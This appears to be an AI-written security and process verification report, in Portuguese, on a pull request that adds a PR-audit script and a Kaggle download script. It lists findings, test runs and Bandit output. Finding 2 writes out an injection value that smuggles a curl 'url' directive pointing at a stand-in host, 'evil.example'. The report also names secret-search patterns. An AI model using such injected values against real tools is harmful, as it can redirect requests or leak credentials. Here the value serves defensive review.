# Verificação — PR-01

Veredito: APROVADO COM RESSALVAS

Rodada 5, sobre `git diff origin/main...claude/clever-johnson-45fgwn` (HEAD `28b78a4`, 13 arquivos). Hipóteses relacionadas: nenhuma. Julguei só o código atual do diff.

Execuções: `pytest -q` com 123 testes passando (70 em `tests/test_*.py` e 53 em `tests/funcionais/`). `bandit -r scripts/ tests/`: nenhum alto, 1 médio, 163 baixos. `pip-audit -r requirements-dev.txt`: nenhuma vulnerabilidade conhecida. `python scripts/auditar_pr.py PR-01 --base origin/main`: REPROVADO PELO PROCESSO, só pela ordem das etapas (código alterado depois da última verificação, e `qa.md` anterior a `verificacao.md`). É o estado esperado antes desta rodada e do próximo QA, e não é defeito do código. As reproduções rodaram na pasta temporária da sessão, com curl falso e repositórios git temporários. Não houve rede nem banco.

## Achados
| # | Severidade (crítica/alta/média/baixa) | Checklist | Arquivo:linha | Descrição | Evidência |
|---|---|---|---|---|---|
| 1 | média | A (afirmações sem evidência) / integridade do processo | scripts/auditar_pr.py:45, scripts/auditar_pr.py:140 | A checagem de ordem tira `tests/funcionais/` do "código do PR" e não o prende a nenhuma etapa. Assim, os testes do QA podem ser alterados ou enfraquecidos depois do `qa.md`, ou depois da verificação, e o auditor aprova. O cabeçalho (l.9-11) promete que as etapas seguem a ordem do processo, mas nada impede mudar os testes funcionais depois do veredito do QA. Neste PR isso aconteceu: o programador alterou `tests/funcionais/test_pr01_funcional.py` em `aea20e3` e `779671f`, depois do QA (`ede5a85`). O auditor só reprova o PR-01 hoje por outro motivo (código depois da verificação). | Repositório temporário com c1 (tarefa e código), c2 (verificação), c3 (QA, teste funcional `assert 1+1==2` e uso de IA) e c4 (teste trocado por `pass`). `auditar_pr.py PR-07 --comando-testes true` sai com `Status: APROVADO PELO PROCESSO` e rc=0. `git log origin/main..HEAD -- tests/funcionais` lista `779671f`, `aea20e3` e `ede5a85`. |
| 2 | baixa | B (entrada usada para montar comando/config) | scripts/baixar_dados.sh:35 | O token que vem do ambiente entra sem tratamento numa linha de config do curl (`--config -`). Uma aspa ou quebra de linha no valor injeta diretivas novas (`url`, `output`, etc.). O caminho do `.env` (l.24) lê uma linha só e remove as aspas, então não é afetado. Quem controla o ambiente é o próprio usuário, por isso o risco é baixo. | `KAGGLE_API_TOKEN=$'abc"\nurl = "https://evil.example/x'` faz o curl falso receber no stdin `header = "Authorization: Bearer abc"` e `url = "https://evil.example/x"`. |
| 3 | baixa | A (afirmações sem evidência) | agentes/registro/PR-01/qa.md:5, agentes/registro/PR-01/qa.md:24, agentes/registro/PR-01/qa.md:51 | O `qa.md` versionado descreve um código que já mudou. Ele diz "51 passam, 1 xfail" e que um veredito trocado sem commit é aprovado (xfail). Hoje são 53 testes funcionais, sem xfail, e esse caso reprova. O auditor já bloqueia (`qa.md` antes de `verificacao.md`), mas o relatório não pode ser lido como atual até o QA rodar de novo. | `pytest --co tests/funcionais` coleta 53 testes. `grep xfail tests/` não acha nada. `test_veredito_alterado_sem_commit_deveria_reprovar` passa com rc=1. |
| 4 | baixa | A (cálculos/rotina) | scripts/auditar_pr.py:318, README.md:18 | A base padrão é a `main` local. Com a `main` local desatualizada, o diff passa a incluir commits que já estão em `origin/main`. Isso infla o "código do PR" e a checagem de `data/`/`.env`. O README mostra o comando sem `--base` e não avisa disso. | A `main` local está 7 commits atrás de `origin/main`. `git diff --name-only main...HEAD` lista 42 arquivos, contra 13 com `origin/main...HEAD`. |
| 5 | baixa | A (contrato da tarefa) | scripts/auditar_pr.py:325, agentes/registro/PR-01/tarefa.md:14-15 | A tarefa define a saída como 0 (aprovado) ou 1 (reprovado). Em erro de argumento, o argparse sai com 2: sem o PR, com opção desconhecida ou com `--base --x` separado. Um orquestrador que só testa `== 1` trataria esse caso como algo diferente de reprovação. | `python scripts/auditar_pr.py` sai com rc=2. O próprio QA registra isso em `tests/funcionais/test_pr01_funcional.py:256`. |
| 6 | baixa | B (credencial ausente/inválida, mensagem clara) | scripts/baixar_dados.sh:24 | Uma linha `export KAGGLE_API_TOKEN=...` no `.env` (formato comum) não é reconhecida, porque o grep exige `^KAGGLE_API_TOKEN=`. O script segue sem cabeçalho e avisa que "o proxy da nuvem autentica". Fora da nuvem, isso termina num 401 do curl, e a mensagem não aponta a causa. Nenhum segredo é exposto. | Regex `'^KAGGLE_API_TOKEN='` na l.24. A mensagem da l.38 assume a nuvem. |
| 7 | baixa | A (afirmações sem evidência) | agentes/processo.md:78, agentes/registro/uso_ia_execucoes.csv:6-15 | O `processo.md` diz que a fonte do uso de IA "será definida no PR-01". O diff não define essa fonte. As 10 linhas do PR-01 estão como `estimado`, e as do programador e do QA vêm sem tokens. Não é defeito de código, mas o compromisso do processo segue aberto e cabe decisão humana. | No CSV, as linhas 6-15 têm `fonte=estimado`, e `tokens_entrada` e `tokens_saida` estão vazios nas linhas de programador e QA. |

Bandit, sem achado relevante: nos scripts há só B404/B603/B607 (subprocess com lista de argumentos, `git` pelo PATH), esperados num auditor que chama o git. O único médio (B108, `tests/funcionais/test_pr01_funcional.py:252`) é um teste que confere que `/tmp/x_qa_pr01` *não* foi criado. Os B106 são tokens fictícios de teste (`segredo-de-teste`, `tok-secreto-123`, `do-ambiente`).

Itens de B conferidos sem achado:
- Nenhum segredo no diff nem no histórico da branch. Busquei em `git log -p origin/main..HEAD` por padrões de token, `postgres://`, `npg_`, `KGAT_` e hex longo, e só apareceram nomes de variável e valores de teste.
- `.gitignore` não foi alterado e mantém `data/` e `.env`.
- A única dependência nova é `pytest>=8,<10`, sem vulnerabilidade conhecida.
- O `subprocess` sempre recebe lista de argumentos, sem shell. A base que começa com `-` é recusada.
- O nome do PR passa por `fullmatch` de `PR-\d{2,}` antes de virar caminho, o que recusa `../`.
- O `.env` é lido com `grep`, sem `source`.
- O token vai ao curl por stdin (o `printf` é builtin) e não aparece nos argumentos nem na saída.
- `--proto '=https'` vale também nos redirecionamentos.
- Um zip inválido ou uma página HTML com 200 não substitui o zip bom. Reproduzi isso, e também com zip vazio, rejeitado por `unzip -t`.
- Na extração, `../` nos nomes foi neutralizado: o arquivo ficou dentro de `data/extraido/`.

## Itens do checklist não aplicáveis
- A, vazamento temporal, vazamento na validação e junções: o PR não toca dados, atributos, modelo nem validação.
- A, cálculo de métricas e unidades (MAE, € e kWh × €/MWh): não há cálculo de métrica.
- A, tratamentos (descarte, truncamento, imputação): não há.
- B, SQL parametrizado e conexão somente leitura do painel e da API: não há SQL, banco, painel nem API no diff.
- B, entradas da API e do painel: não há. As entradas do CLI (PR, base) são validadas.
- B, Docker e GitHub Actions: o diff não tem `Dockerfile` nem workflow.
- B, `.claude/agents/`: o diff não mexe nesses arquivos.

## O que não consegui verificar e por quê
- Se `https://api.kaggle.com/v1/competitions/data/download-all/...` aceita `Authorization: Bearer <KAGGLE_API_TOKEN>`, como dizem `.env.example` e `scripts/baixar_dados.sh`: a revisão é estática e não chamei o Kaggle real. Os testes usam curl falso.
- Como o `unzip` padrão (Info-ZIP 6.0) trata um zip com link simbólico seguido de uma entrada escrita através dele (`scripts/baixar_dados.sh:67`): o `unzip` deste ambiente tem um wrapper que grava links como arquivo comum, então não reproduz o comportamento de uma máquina comum. A origem é o Kaggle por HTTPS, o que limita o risco. No ramo sem `unzip`, o `zipfile.extractall` não cria links.
- O modelo, o esforço e os tokens das linhas de uso de IA: são declarações do registro, sem fonte medida que eu pudesse conferir.
